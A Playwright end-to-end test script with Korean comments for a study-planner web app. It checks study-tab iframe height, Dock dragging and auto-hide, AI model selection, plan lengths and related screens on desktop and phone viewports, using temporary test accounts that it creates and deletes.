// 화면 검사(브라우저) — `npm run dev` 로 앱을 켜 둔 상태에서 `npm run e2e` (기본 http://127.0.0.1:8787, 다른 주소는 BASE=…)
// 지금까지 실제로 깨졌던 것만 봐요. 컴퓨터(1300×900) · 폰(390×844) 크기 둘 다:
//   ① 과목 탭 높이 — 어느 길로 들어와도(바로 주소 · 영어 · 논문 · AI 탭에서 전환 · 과목끼리 · 새로고침) iframe 이 화면 끝까지 (2026-10-11)
//   ② 여러 파일 페이지 — style.css · app.js 가 sandbox iframe 안에서 불러와지는지 (흰 화면에 글자만 뜨던 문제, 2026-10-10)
//   ③ AI 공부책 — 책장 · 모든 장 · 복습 · 용어 사전이 오류 없이, 가로로 넘치지 않게
//   ④ 논문 쉽게 읽기 — 목록 · 한 편(장면 · 퀴즈 · 목차) · 복습
//   ⑤ 내 AI 모델 — 일정 AI 비서 칸에 고르기가 보이고, 바꾸면 계정에 저장돼 다시 열어도 그대로
//   ⑥ 자정 AI 점수 — 지난 날 그날 화면에 점수 · 한 줄 평 · 매긴 모델, 오늘은 안 보여요
//   ⑦ 계획 길이 — 직접 입력 '3' 은 3분으로 저장되고, 다음 계획의 기본 길이는 그대로 1시간 (전에 넣은 길이를 따라가지 않아요)
//   ⑧ Dock 순서 — '대화' 아이콘을 끌어서 맨 앞으로 → 계정에 저장, 새로고침해도 그대로, 끄는 동안 링크가 열리지 않아요
//   ⑨ 친구 페이지 숨기기 — 친구가 공개한 Dock 페이지 · 공부 과목 탭을 '내 화면에서 숨기기', 프로필에서 다시 보이기
//   ⑩ Study 그래프 — 영어 · 논문 · AI · 과목 페이지마다 [내용 | 그래프], 크기 기준 · 크기가 계정에 저장, 점을 누르면 그 내용으로
//   ⑪ Brain — 노트 + 공부를 한 나무로: 맨 위엔 큰 개념 5개, 누르면 안으로, 공부 점은 원래 화면, 가져오기는 다시 올려도 그대로 (2026-10-13)
//   ⑪-b 노트 우클릭 — 목록 · Brain 점 · Brain 목록에서 (폰은 길게 누르기, 키보드 Shift+F10): 이름 바꾸기(다른 노트 [[링크]] 도) · 새 하위 노트(Edit) · 옮기기 · 지우기 Undo / 5초 뒤 · 화면을 떠나면 바로 (2026-10-15)
//   ⑫ 뉴스 — 하루 한 호 (가독성 · 한국어) · 분야 · 기사 시트 · 메모 + 반박 · j/k · Esc (2026-10-13)
//   ⑬ 경영 마이크로디그리 — 모듈 지도 · 현황판 · 하루 60/90/120분 · 2주 계획 · 카드(정적 이익 지도 · 더 자세히 · 퀴즈 · AI 튜터) · 케이스(내 답 먼저) · 연습문제 채점 · 오늘 · 회사 세우기 세금 계산 · 용어 찾기 (2026-10-14)
//   ⑬-3 SW 과정 — 첫 화면 · 목차는 3D 깊이 길(목록 보기 = 예전 종이 목록) · 책 네 권 · 카드 속 설명 그림(단계 · 끌기 · 영상) · 밤 · 튜터 크기 · 그림 모아 보기 · Dock 으로 돌아오면 보던 카드 · 스크롤 그대로 (2026-10-20)
//   ⑭ 홈 오늘 링 끌기 — 마우스를 대면 선 · 끌면 +분 · 놓으면 이름 칸(Enter 저장 · Esc 취소) · 거꾸로 · 겹침 · 그냥 누르면 원래대로 · 전체 쪽 오늘 링 · 친구 차트 · 터치는 그대로 (2026-10-15)
//   ⑮ 하루 계획표 짧은 일정 — 맞닿은 일정은 위아래로(5분 휴식 + 바로 뒤 시험) · 붙어 있으면 그 칸만 30px 로 늘어남 · 진짜 겹침은 나란히 · 늘어난 칸의 빈 칸 시각 · 끌기 시각 (2026-10-15)
//   ⑯ 홈 Day 쪽 ‹ 날짜 › — › 내일(바늘 없음 · 오늘로) · 내일에 끌어 넣기 → 그 날짜 · 새로 열어도 고른 날 · 지난 기억은 오늘 · ‹ 어제 점수 · 링 누르면 그날 계획표 (2026-10-15)
//   ⑰ 계획 복사 · 붙여넣기 — 마우스 올리고 ⌘C · 붙일 시각에 ⌘V(우선순위까지) · ⌘Z 되돌리기 · ⌘⇧Z 다시 · Shift+클릭 여러 개(간격 그대로) · 다른 앱의 "07:00–07:30 이름" 줄 · 그냥 글은 무시 · 홈 시계 링 시각 (2026-10-16)
//   ⑱ 일기 친구 — 친구 없으면 탭 하나 · 같은 팀도 403 · 아이디로 초대 → 친구 화면의 초대 띠에서 수락 → 탭 둘 · 새 일기 기본 공개 → 친구가 읽음 · 비공개면 자물쇠만(글은 서버에서도 안 와요)
//      · 지난 일기 비공개 · 친구 탭 읽기 · 친구 아닌 사람은 403 · 일기는 누구나(자물쇠 없음, 2026-10-21) · 끊기 → 다시 403 (2026-10-19)
//   ⑳ Obsidian — 누르기 = 고르기 · 고른 채 다른 점 = 연결(서버 · 새로 열어도) · 두 번 = 들어가기(연결 안 생김) · ← 뒤로(확대 · 고른 점 그대로) · 노트 ← 뒤로 · 우클릭 만들기(누른 자리) · 이름 · 연결 · 선 우클릭 끊기 · 서버에서 지운 뒤 되살리기 · ⌘Z/⌘⇧Z · Dock 한 칸 위 (2026-10-22)
//   ㉓ 관계 종류 — 연결 → '어떤 관계예요?' 칩 → 색 · 점선 선 · ⌘Z · 선 우클릭 관계 바꾸기 · Esc = 관련 · AI 제안함 확정/거절 · 맨 위 노트 자리 칩 (2026-10-24, e2e-onto.mjs)
//   ㉔ 화면 꾸미기 — 기본값은 theme.css 를 빼도 같은 색 · 프로필 메뉴 창에서 강조 색 · 배경화면 · 투명도 줄이기 바로 적용 · 키보드 · 계정 저장(새로 열기 · 사본 없이) · 409 면 서버 값 · 기본으로 (2026-10-24, e2e-theme.mjs)
//   ㉕ 집중 섬 — 집중 중에만 맨 위 가운데 검은 알약 · 눌러서 카드(+5분 · 일시정지 · 멈추기) · 다른 화면 · 체험 띠/공지와 안 겹침 · 끝 알약 (2026-10-24, e2e-island.mjs)
//   ㉘ 읽기 쉬움 — 주요 화면 글자 11px 이상 · 긴 글 12.5px 이상 · 작은 글 대비 4.5 · 홈 Tab 마다 초점 테 · 화면 바꿀 때 blur 없음 · 꾸밈 무한 반복 없음 (2026-11-16, e2e-read.mjs)
//   ㉖ 할 일 보드 — 체크리스트 [보드 | 목록] · 새 할 일 · 끌어서 진행 중 → 완료(done 1) · ⌘Z/⌘⇧Z · 키보드 ← · 작은 할 일 2/3 · 필터 · 칸 더하기/지우기 · 홈 CheckList 숫자 · 폰 칸 하나씩 (2026-10-24, e2e-board.mjs)
//   ㉙ 가벼운 첫 화면 — #/ 에서 관리자 · SVM · Psychology · MBA 모듈/CSS 안 받기 · CDN 이 멈춰도 홈 · Dock 마다 처음 열어도 그려짐 · SW 저장이 상관없는 API 캐시를 안 지움 (2026-11-16, e2e-lazy.mjs)
//   ㉚ script-src 규칙 — 막는 모드로 바꿔 끼워도 홈 · 밝기 · 멈춤 복구 · 논문 옛 주소 · 수식 · 미리보기 · Dock 파비콘이 움직임 · 회원 파일은 앱 스크립트가 못 됨 (2026-12-26, e2e-csp.mjs). 다른 모든 구역의 위반도 모아 맨 끝에 봐요 (lib/csp-watch.mjs)
//      코드로 꾸미기 — JS 칸 없음 · 예전 JS 는 안 돌고 DB 에만 · CSS · HTML · 이름 · 아이콘 (2026-12-26, e2e-customize.mjs)
//   ㉑ 계획 되돌리기 — 옮기기 · 길이 · 이름 · 지우기 · 추가 · ⌘Z/⌘⇧Z/Ctrl+Z/Ctrl+Y, 서버 값으로 확인 (2026-10-22)
//   ㉒ 일기 블록 편집기 되돌리기 — 글 · Enter · "- " 목록을 한 단계씩, 커서 자리 · 저장된 값까지 (2026-10-22)
//   ⑲ CIM 투자자산운용사 (미니멀) — Dock 'CIM' · 처음 안내 한 번 · 오늘(시험일 · 4단계 · 버튼 하나) · 오늘 공부(읽기 → 문제 · 새로 고침 이어서) · AI 패널(문맥 · 크기) · 공부(목록 · 한 장씩 · 목차 · 그림) · 시험(네 줄 · 저장 · 모의고사 · 숫자) · 옛 주소 · Dock 기억 (2026-10-22)
// 처음 한 번: `npm install` 후 `npx playwright install chromium`. 임시 계정(t_e2e…)을 만들었다가 지워요.
import { createRequire } from "node:module";
import { execFileSync } from "node:child_process";
import { ontoE2E } from "./e2e-onto.mjs";
import { themeE2E } from "./e2e-theme.mjs";
import { islandE2E } from "./e2e-island.mjs";
import { boardE2E } from "./e2e-board.mjs";
import { noteFilesE2E } from "./e2e-notefiles.mjs";
import { svmE2E } from "./e2e-svm.mjs";
import { psyE2E } from "./e2e-psy.mjs";
import { cimCbtE2E } from "./e2e-cimcbt.mjs";
import { readE2E } from "./e2e-read.mjs";
import { gestE2E } from "./e2e-gest.mjs";
import { lazyE2E } from "./e2e-lazy.mjs";
import { homesE2E } from "./e2e-homes.mjs";
import { plannerE2E } from "./e2e-planner.mjs";
import { routinesE2E } from "./e2e-routines.mjs";
import { phoneGlassE2E } from "./e2e-phone-glass.mjs";
import { phoneTouchE2E } from "./e2e-phone-touch.mjs";
import { reportE2E } from "./e2e-report.mjs";
import { portraitE2E } from "./e2e-portrait.mjs";
import { cspE2E } from "./e2e-csp.mjs";
import { customizeE2E } from "./e2e-customize.mjs";
import { watchCsp } from "./lib/csp-watch.mjs";
import { section, count, aiMock, writeSummary } from "./lib/sections.mjs";

const BASE = process.env.BASE || "http://127.0.0.1:8787";
const { chromium } = (() => { try { return createRequire(import.meta.url)("playwright"); } catch (e) { if (!process.env.NODE_PATH) throw e; return createRequire(process.env.NODE_PATH.split(":")[0] + "/x")("playwright"); } })(); // NODE_PATH 로 다른 곳의 playwright 도 쓸 수 있어요
const H = { "x-trio": "1", "content-type": "application/json" };
let fails = 0;
const ok = (cond, msg) => { console.log((cond ? "PASS " : "FAIL ") + msg); count(!!cond); if (!cond) fails++; };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
// 조건이 참이 될 때까지 짧게 다시 물어요 (정해진 sleep 대신). 끝내 거짓이면 마지막 값을 돌려줘요
const until = async (fn, timeout = 5000, every = 100) => { const end = Date.now() + timeout; let v; for (;;) { v = await fn(); if (v || Date.now() > end) return v; await sleep(every); } };
for (let i = 0; i < 40; i++) { try { await fetch(BASE + "/"); break; } catch { await sleep(500); } }

// E2E_VIEWPORTS=desktop | phone | desktop,phone(기본) — scripts/test.mjs 는 둘을 따로 띄워 같이 돌려요.
// 따로 돌 때 서로 안 부딪히게 계정 이름 끝에 E2E_WORKER(한 글자)를 붙여요.
const VIEWPORTS = (process.env.E2E_VIEWPORTS || "desktop,phone").split(",");
execFileSync("node", ["scripts/test-cleanup.mjs", "--stale"], { stdio: "ignore" }); // 지난번에 멈춘 실행이 남긴 2시간 넘은 t_… 계정
const tag = Date.now().toString(36) + (process.env.E2E_WORKER || "").replace(/[^a-z0-9]/g, "").slice(0, 2), user = "t_e2e" + tag, friend = "t_e2f" + tag, outsider = "t_e2o" + tag, lockedU = "t_e2l" + tag, appsU = "t_e2h" + tag; // lockedU = ⑧-6 잠긴 기능만 있는 새 친구 (구역 안에서 만들어요) · outsider = ⑱ 같은 팀이지만 일기 기능이 없는 사람 · appsU = ⑧-7 Dock 에 보일 앱을 한 번도 안 고른 사람
// 컴퓨터 · 폰을 같이 돌릴 때는 실행마다 임시 팀을 따로 — 한 팀이면 서로의 집중 · 상태가 보여서 화면이 달라져요 (집중 섬 띠 검사가 그래서 실패했어요)
const TEAM = process.env.E2E_WORKER ? "t_team_" + tag : "swx2";
if (TEAM !== "swx2") execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", `INSERT OR IGNORE INTO teams (id, name, code, created_at) VALUES ('${TEAM}', '검사 ${tag}', '${tag}', ${Date.now()})`], { stdio: "ignore" });
execFileSync("node", ["scripts/add-user.mjs", user, "화면검사", "password1", "--team=" + TEAM, "--features=all", "--dock=all"], { stdio: "ignore" }); // --dock=all: 기본으로 빼 두는 CIM · Obsidian 도 Dock 에 (그 아이콘을 누르는 구역이 많아요)
execFileSync("node", ["scripts/add-user.mjs", friend, "검사친구", "password1", "--team=" + TEAM, "--features=all"], { stdio: "ignore" }); // ⑨ 공개 페이지를 올리는 친구
execFileSync("node", ["scripts/add-user.mjs", outsider, "모임밖", "password1", "--team=" + TEAM, "--features=all"], { stdio: "ignore" });
let dockMoreUser = false, dockAppsUser = false; // ⑧-6 · ⑧-7 계정은 한 번만 만들어요 (컴퓨터 · 폰이 같이 써요)
const cleanup = () => execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", `DELETE FROM users WHERE username IN ('${user}', '${friend}', '${outsider}', '${lockedU}', '${appsU}'); DELETE FROM teams WHERE id = '${TEAM}' AND id <> 'swx2'`], { stdio: "ignore" }); // 페이지 · 기록은 같이 지워져요 (ON DELETE CASCADE)

// 과목 페이지: 화면을 꽉 채우는 한 장짜리 · 여러 파일(style.css · app.js)짜리
const FULL = `<!doctype html><meta charset="utf-8"><style>html,body{margin:0;height:100%}body{display:grid;place-items:center;background:#1b6}</style><p>꽉 차야 해요</p>`;
const MULTI = {
  "index.html": `<!doctype html><meta charset="utf-8"><link rel="stylesheet" href="style.css"><p id="t">아직</p><script src="app.js"></script>`,
  "style.css": `#t { color: rgb(255, 0, 128); }`,
  "app.js": `document.getElementById("t").textContent = "JS OK";`,
};

const browser = await chromium.launch(process.env.CHROME ? { executablePath: process.env.CHROME } : {});
const csp = watchCsp(browser, BASE); // 모든 구역에서 난 CSP 위반(시험 모드 포함) → 맨 끝에서 하나라도 있으면 실패
try {
  for (const [w, h, tv] of [[1300, 900, "컴퓨터", "desktop"], [390, 844, "폰", "phone"]].filter((v) => VIEWPORTS.includes(v[3]))) {
    const ctx = await browser.newContext({ viewport: { width: w, height: h } });
    const login = await ctx.request.post(BASE + "/api/auth/login", { headers: H, data: { username: user } });
    ok(login.ok(), `${tv} · 임시 계정 로그인`);
    const mk = async (data) => (await (await ctx.request.post(BASE + "/api/pages", { headers: H, data })).json()).page.id;
    const A = await mk({ title: "검사 A", place: "study", files: { "index.html": FULL } });
    const B = await mk({ title: "검사 B", place: "study", files: { "index.html": FULL } });
    const M = await mk({ title: "검사 여러 파일", files: MULTI });

    const p = await ctx.newPage();
    let errs = [];
    p.on("pageerror", (e) => errs.push(e.message));
    // 바깥 자원(Google Fonts · jsdelivr · YouTube …)을 못 받은 건 앱 오류가 아니에요 — 검사하는 컴퓨터의 인터넷이 잠깐 끊기면 화면 검사가 줄줄이 실패했어요.
    // 앱 주소(BASE)에서 난 "Failed to load resource" 와 그 밖의 콘솔 오류는 그대로 잡아요
    const outside = (m) => /^Failed to load resource/.test(m.text()) && !(m.location()?.url || "").startsWith(BASE);
    p.on("console", (m) => { if (m.type() === "error" && !outside(m)) errs.push(m.text()); });
    // 앱을 새로 열어요 — 같은 문서에서 # 뒤만 바꾸면 껍데기가 남아서, "AI 탭에서 새로 열고 → 과목 탭" 같은 실제 순서를 흉내 내지 못해요
    // 진행 중인 요청 수 — 서비스 워커가 뒤에서 다시 받는 것(x-swr)까지 (페이지의 networkidle 은 그걸 못 봐요)
    const inflight = new Map(), lastNet = { t: Date.now() };
    const netOn = (r) => { inflight.set(r, Date.now()); lastNet.t = Date.now(); }, netOff = (r) => { inflight.delete(r); lastNet.t = Date.now(); };
    ctx.on("request", netOn); ctx.on("requestfinished", netOff); ctx.on("requestfailed", netOff);
    // go(hash, sel) waits for that screen's root; go(hash, ms) for any view. Then: no request for 500ms (SW included) and #main unchanged for 400ms
    // (api-fresh redraws 250ms after a different answer). ms / 3s caps the wait — the old fixed sleep is the upper bound.
    // 앞 화면에서 끝나지 않고 남은 요청(끊긴 영상 · 서비스 워커 쪽)은 세지 않아요 — 이번 화면을 연 뒤 시작한 것만
    const busy = (since) => { for (const t of inflight.values()) if (t >= since) return true; return false; };
    const settle = async (max, since = Date.now()) => {
      const end = Date.now() + max;
      await p.waitForSelector("#main > .host:not(:empty)", { timeout: max }).catch(() => {});
      while (Date.now() < end && (busy(since) || Date.now() - lastNet.t < 500)) await sleep(50);
      await p.evaluate((cap) => new Promise((res) => { const m = document.querySelector("#main"); if (!m) return res(); let t = setTimeout(done, 400); const stop = setTimeout(done, cap); const o = new MutationObserver(() => { clearTimeout(t); t = setTimeout(done, 400); }); o.observe(m, { childList: true, subtree: true }); function done() { o.disconnect(); clearTimeout(t); clearTimeout(stop); res(); } }), Math.max(400, end - Date.now())).catch(() => {});
    };
    const go = async (hash, wait = 1800) => {
      const T0 = Date.now(); await p.goto("about:blank"); await p.goto(BASE + "/" + hash); const T1 = Date.now();
      if (typeof wait === "string") { await p.waitForSelector(wait, { timeout: 10000 }).catch(() => {}); await settle(3000, T0); } else await settle(Math.max(wait, 1200), T0);
      if (process.env.GO_TIMING) console.log("GO", hash, wait, T1 - T0, Date.now() - T1, inflight.size, [...inflight.keys()].map((r) => r.url().slice(-60)).join(" "));
    };
    // 바깥(API · 다른 계정)에서 넣은 자료를 화면이 보게: 서비스 워커의 API 캐시를 비워요 (pwa.js 가 로그아웃 때 하듯이)
    const freshApi = () => p.evaluate(async () => { for (const n of await caches.keys()) if (n.startsWith("dsm-api-")) await caches.delete(n); }).catch(() => {});
    // ⌘Z 는 메뉴 · 이름 칸이 떠 있거나 글 칸에 커서가 있으면 듣지 않아요 (undo.js) → 그게 다 닫힐 때까지 (+ 되돌리기 기록이 쌓일 한 틈)
    const idle = async () => { await until(() => p.evaluate(() => !document.querySelector(".cm, .nm-back, .bi") && !/^(INPUT|TEXTAREA)$/.test(document.activeElement?.tagName || "") && !document.activeElement?.isContentEditable), 3000); await sleep(150); };
    // Obsidian 처음 안내(.bi)는 brain 구역이 검사해요. 다른 구역은 그게 이미 지나간 걸로 — 혼자 돌리면 안내가 ⌘Z · 누르기를 막았어요 (구역 순서에 기대던 것)
    const introSeen = () => p.evaluate(async () => { const me = (await (await fetch("/api/me")).json()).user; localStorage.setItem("trio-brain-intro:" + me.id, "1"); });
    const hop = async (hash, sel, wait = 350) => { await p.evaluate((x) => { location.hash = x; }, hash); await p.waitForSelector(sel, { timeout: 8000 }).catch(() => {}); await sleep(wait); };
    // 구역 하나만 골라 돌리면 앞 구역이 열어 둔 앱 화면이 없어요 (about:blank 에서는 localStorage 를 못 읽어요) → 앱 밖이면 홈을 먼저 열어요
    // Dock 아이콘 누르기 — 폰(2026-12-07)은 앞 5칸만 선반에 있어서, 밀린 앱은 사람처럼 더보기 → 격자 칸을 눌러요 (같은 a.rail-btn 이라 '보던 곳으로' · '다시 누르면 위로'도 그대로)
    const dockGo = async (nav) => {
      if (await p.locator(`#dock-list a.rail-btn[data-nav="${nav}"]`).first().isVisible()) return p.click(`#dock-list a.rail-btn[data-nav="${nav}"]`);
      if (!(await p.locator("#dock-more-pop").count())) await p.click("#dock-more-btn");
      await p.click(`#dock-more-pop a.dm-tile[data-nav="${nav}"]`);
    };
    const sec = (name, fn) => section(name, async () => { if (!p.url().startsWith(BASE)) await go("#/", 1200); await fn(); });

    // ---------- ① 과목 탭 높이 ----------
    await sec("study-tabs", async () => {
    const frameFill = () => p.evaluate(() => {
      const f = document.querySelector(".study-body iframe"), m = document.querySelector("#main").getBoundingClientRect(), r = f?.getBoundingClientRect();
      return r ? { h: Math.round(r.height), gap: Math.round(m.bottom - r.bottom), mh: Math.round(m.height) } : { h: 0, gap: 999, mh: Math.round(m.height) };
    });
    const filled = async (label) => { await sleep(1500); const f = await frameFill(); ok(f.h > f.mh * 0.7 && f.gap < 40, `${tv} · 과목 탭 높이 — ${label} (iframe ${f.h}px / 화면 ${f.mh}px)`); };
    await go("#/study/" + A); await filled("바로 주소");
    for (const [from, name] of [["#/english", "영어"], ["#/papers", "논문"], ["#/books", "AI"]]) {
      await go(from); await p.click(`#study-switch [data-sub="p:${A}"]`); await filled(`${name} 탭에서 전환`);
    }
    await p.click(`#study-switch [data-sub="p:${B}"]`); await filled("과목에서 다른 과목으로");
    await p.reload(); await sleep(800); await filled("새로고침");
    await p.click('#study-switch [data-sub="english"]'); await sleep(1500);
    const back = await p.evaluate(() => { const o = document.querySelector("#main > .host"), wr = document.querySelector(".study-wrap"); return { fill: o.classList.contains("study-fill"), fits: wr.scrollHeight <= wr.clientHeight + 1 }; });
    ok(!back.fill && back.fits, `${tv} · 과목에서 영어로 돌아가면 높이 고정이 풀려요`);

    });
    // ---------- ⑤ 내 AI 모델 — 일정 AI 비서 칸에서 보이고 바꾸면 계정에 남아요 ----------
    await sec("ai-model", async () => {
    await go("#/calendar/" + new Date(Date.now() + 9 * 3600e3).toISOString().slice(0, 10), 2500);
    const pick = p.locator(".aic-pick select").first();
    const hasPick = await pick.count() > 0;
    if (hasPick) { await p.waitForFunction(() => document.querySelectorAll(".aic-pick select option").length > 1, null, { timeout: 8000 }).catch(() => {}); await pick.selectOption("cohere"); await sleep(1200); }
    const saved = hasPick ? (await (await ctx.request.get(BASE + "/api/me")).json()).user.ai_model : null;
    await go("#/calendar/" + new Date(Date.now() + 9 * 3600e3).toISOString().slice(0, 10), 2500);
    const shown = hasPick ? await p.locator(".aic-pick select").first().inputValue().catch(() => "") : "";
    ok(hasPick && saved === "cohere" && shown === "cohere", `${tv} · 일정 AI 비서 — 모델 고르기 칸이 보이고, 바꾸면 계정에 저장 (${saved || "없음"} · 다시 열면 ${shown || "없음"})`);
    await ctx.request.patch(BASE + "/api/me", { headers: H, data: { ai_model: "" } });

    });
    // ---------- ⑦ 계획 길이: 직접 입력 3 → 3분, 다음 기본값은 1시간 ----------
    await sec("plan-length", async () => {
    try {
      const day7 = new Date(Date.now() + 9 * 3600e3 + 2 * 864e5).toISOString().slice(0, 10); // 모레 (지금 시각 줄과 겹치지 않게)
      await go("#/calendar/" + day7, 2500);
      const hr = w > 600 ? 9 : 14, label7 = `3분 스트레칭 ${tv}`; // 컴퓨터 · 폰이 같은 날을 써서 칸이 겹치지 않게
      await p.locator(`.hour[data-h="${hr}"] [data-slot]`).first().click({ position: { x: 40, y: 3 }, timeout: 8000 }); // 그 시각 칸 (가려져 있으면 여기서 실패해요)
      const f = p.locator("[data-slot-form]").first();
      await f.waitFor({ timeout: 5000 });
      const def1 = await f.locator("select[name=mins]").inputValue().catch(() => "");
      await f.locator("[name=text]").fill(label7);
      await f.locator("select[name=mins]").selectOption("custom");
      await f.locator("[name=mins_text]").fill("3");
      await f.locator("[name=text]").press("Enter");
      await sleep(1500);
      const saved = (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day7)).json()).plans.find((x) => x.text === label7);
      const def2 = await p.locator("[data-slot-form] select[name=mins]").first().inputValue().catch(() => "(창 없음)");
      ok(def1 === "60" && saved?.mins === 3 && def2 === "60", `${tv} · 계획 길이 — 직접 입력 3 → ${saved ? saved.mins + "분" : "저장 안 됨"} · 기본값 처음 ${def1} → 다음 ${def2}`);
    } catch (e) { const why = String(e.message).split("\n").filter((l) => /intercept|stable|outside|visible/.test(l)).slice(-2).join(" / "); ok(false, `${tv} · 계획 길이 — ${String(e.message).split("\n")[0]}${why ? " · " + why : ""}`); }

    });
    // ---------- ⑧ Dock 순서: '대화'를 끌어서 맨 앞으로 ----------
    await sec("dock-order", async () => {
    try {
      await ctx.request.patch(BASE + "/api/me", { headers: H, data: { dock_order: null } });
      await go("#/", 2200);
      const order = () => p.evaluate(() => [...document.querySelectorAll("#dock-list > [data-dock]")].map((x) => x.dataset.dock));
      const mid = async (k) => { const bb = await p.locator(`#dock-list > [data-dock="${k}"]`).boundingBox(); return { x: bb.x + bb.width / 2, y: bb.y + bb.height / 2 }; };
      // 폰(2026-12-07)은 선반에 앞 5칸만 보여요 — 보이는 5번째 칸을 맨 앞으로 끌어요 (대화는 더보기로 밀려 있을 수 있어요)
      const shelf = await p.evaluate(() => [...document.querySelectorAll("#dock-list > [data-dock]:not(.ph-over)")].map((x) => x.dataset.dock));
      const pick = w < 861 ? shelf[shelf.length - 1] : "nav:room";
      const first = (await order())[0], from = await mid(pick), to = await mid(first), vert = Math.abs(to.y - from.y) > Math.abs(to.x - from.x);
      await p.mouse.move(from.x, from.y); await p.mouse.down();
      await p.mouse.move(from.x + (vert ? 0 : -8), from.y + (vert ? -8 : 0), { steps: 3 });
      await p.mouse.move(to.x - (vert ? 0 : 8), to.y - (vert ? 8 : 0), { steps: 12 });
      const lifted = await p.evaluate(() => !!document.querySelector("body > .dock-ghost") && !!document.querySelector("#dock-list .dock-hole")); // 맥처럼 빠져나와 따라와요
      await p.mouse.up(); await sleep(1200);
      const landed = await p.evaluate(() => !document.querySelector(".dock-ghost, .dock-hole"));
      const moved = (await order())[0], stayed = await p.evaluate(() => location.hash);
      const savedOrder = (await (await ctx.request.get(BASE + "/api/me")).json()).user.dock_order;
      await p.reload(); await sleep(2200);
      const after = (await order())[0];
      ok(moved === pick && savedOrder[0] === pick && after === pick && stayed === "#/" && lifted && landed, `${tv} · Dock 순서 — 빠져나와 끌기 ${lifted} · 착지 ${landed} · 끌어서 맨 앞: ${moved} · 저장 ${savedOrder[0]} · 새로고침 ${after} · 링크 안 열림 ${stayed === "#/"}`);
      await ctx.request.patch(BASE + "/api/me", { headers: H, data: { dock_order: null } });
    } catch (e) { ok(false, `${tv} · Dock 순서 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑧-2 Dock 자동 숨김: 우클릭으로 켜기 → 숨음 · 본문 넓어짐 → 왼쪽 끝에 마우스 → 나옴 → 떠나면 숨음 → 새로고침해도 기억 ----------
    await sec("dock-hide", async () => {
    try {
      await go("#/", 2200);
      const st = () => p.evaluate(() => { const r = document.querySelector(".rail.dock").getBoundingClientRect(), m = document.querySelector(".main").getBoundingClientRect(); return { x: Math.round(r.right), main: Math.round(m.left), on: document.documentElement.classList.contains("dock-autohide") }; });
      if (w < 861) { // 폰은 아래 탭바 그대로
        await p.evaluate(() => { localStorage.setItem("dock-autohide", "1"); }); await p.reload(); await sleep(2200);
        const s = await st(); ok(s.x > 0, `${tv} · Dock 자동 숨김 — 폰은 탭바 그대로 (오른쪽 끝 ${s.x})`);
        await p.evaluate(() => localStorage.removeItem("dock-autohide")); await p.reload(); await sleep(1500); return;
      }
      const before = await st();
      const gap = await p.evaluate(() => { const a = document.querySelector(".rail-nav").getBoundingClientRect(), f = document.querySelector(".rail-foot").getBoundingClientRect(), r = document.querySelector(".rail.dock").getBoundingClientRect(); return { x: r.left + 6, y: f.top > a.bottom + 4 ? (a.bottom + f.top) / 2 : r.top + 6 }; });
      await p.mouse.click(gap.x, gap.y, { button: "right" }); // 아이콘 없는 빈 곳
      await p.locator('.cm [data-k="hide"]').click(); await p.mouse.move(700, 400); await sleep(900);
      const hidden = await st();
      await p.mouse.move(2, 400); await sleep(500);
      const peek = await st();
      await p.mouse.move(700, 400); await sleep(900);
      const gone = await st();
      await p.reload(); await sleep(2200);
      const kept = await st();
      await p.keyboard.press(process.platform === "darwin" ? "Meta+Alt+KeyD" : "Control+Alt+KeyD"); await sleep(600);
      const off = await st();
      ok(hidden.on && hidden.x <= 0 && hidden.main < before.main && peek.x > 40 && gone.x <= 0 && kept.on && !off.on && off.x > 40,
        `${tv} · Dock 자동 숨김 — 켜기 ${hidden.on}/${hidden.x} · 본문 ${before.main}→${hidden.main} · 끝에 대면 ${peek.x} · 떠나면 ${gone.x} · 새로고침 ${kept.on} · ⌥⌘D 끄기 ${!off.on}`);
    } catch (e) { ok(false, `${tv} · Dock 자동 숨김 — ${String(e.message).split("\n")[0]}`); }
      await p.evaluate(() => { try { localStorage.removeItem("dock-autohide"); document.documentElement.classList.remove("dock-autohide", "dock-peek"); } catch {} });
    });
    // ---------- ⑧-3 Dock 확대 · Settings: 마우스 아래 아이콘이 가장 크고(커서 높이와 같은 아이콘) · 끌면 원래 자리 · 내 메뉴 Settings → 크기 바꾸면 바로 · 나오는 범위 ----------
    await sec("dock-settings", async () => {
    try {
      if (w < 861) { await go("#/settings", 1800); const has = await p.locator(".set-nav [data-tab]").count(); ok(has === 8, `${tv} · Settings — 폰에서도 열림 (분류 ${has})`); return; }
      await go("#/", 2200);
      const icons = () => p.evaluate(() => [...document.querySelectorAll(".rail.dock #dock-list > [data-dock] > .app-ic, .rail.dock #dock-list > a.rail-btn > .app-ic")].map((ic) => { const r = ic.getBoundingClientRect(); return { w: Math.round(r.width), y: Math.round(r.top + r.height / 2), k: ic.parentElement.dataset.dock }; }));
      const base = await icons(), mid = base[3];
      await p.mouse.move(30, mid.y, { steps: 4 }); await sleep(700);
      const big = await icons(), top = big.reduce((a, b) => (b.w > a.w ? b : a));
      const under = Math.abs(top.y - mid.y) <= 30 && top.k === mid.k, grew = top.w >= Math.round(base[3].w * 1.4);
      await p.mouse.down(); await p.mouse.move(30, mid.y + 12, { steps: 3 }); await sleep(80); const pressed = await icons(); await p.mouse.move(30, mid.y, { steps: 2 }); await p.mouse.up(); // 끌기 시작 = 원래 자리
      const flat = pressed.every((x, i) => Math.abs(x.y - base[i].y) <= 2 && Math.abs(x.w - base[i].w) <= 4); // 마우스 아래 아이콘은 hover 1.07배
      // 위 검색 · 아래 타이머 · 프로필은 고정, 벌어진 앱 줄이 그쪽으로 넘어가지 않아요 (맨 위 · 맨 아래 앱에 마우스)
      const fixed = () => p.evaluate(() => { const q = (s) => { const r = document.querySelector(s)?.getBoundingClientRect(); return r ? [Math.round(r.top), Math.round(r.bottom), Math.round(r.width)] : null; }; const ics = [...document.querySelectorAll(".rail-nav .rail-btn > :first-child")].map((x) => x.getBoundingClientRect()); return { s: q("#open-palette > :first-child"), t: q("#timer-btn > :first-child"), m: q("#me-btn .av"), first: Math.round(Math.min(...ics.map((r) => r.top))), last: Math.round(Math.min(Math.max(...ics.map((r) => r.bottom)), document.querySelector(".rail-nav").getBoundingClientRect().bottom)) }; }); // 넘치면 스크롤 칸이 잘라요
      await p.mouse.move(700, 400); await sleep(900);
      const f0 = await fixed();
      await p.mouse.move(30, base[0].y, { steps: 4 }); await sleep(800); const fTop = await fixed();
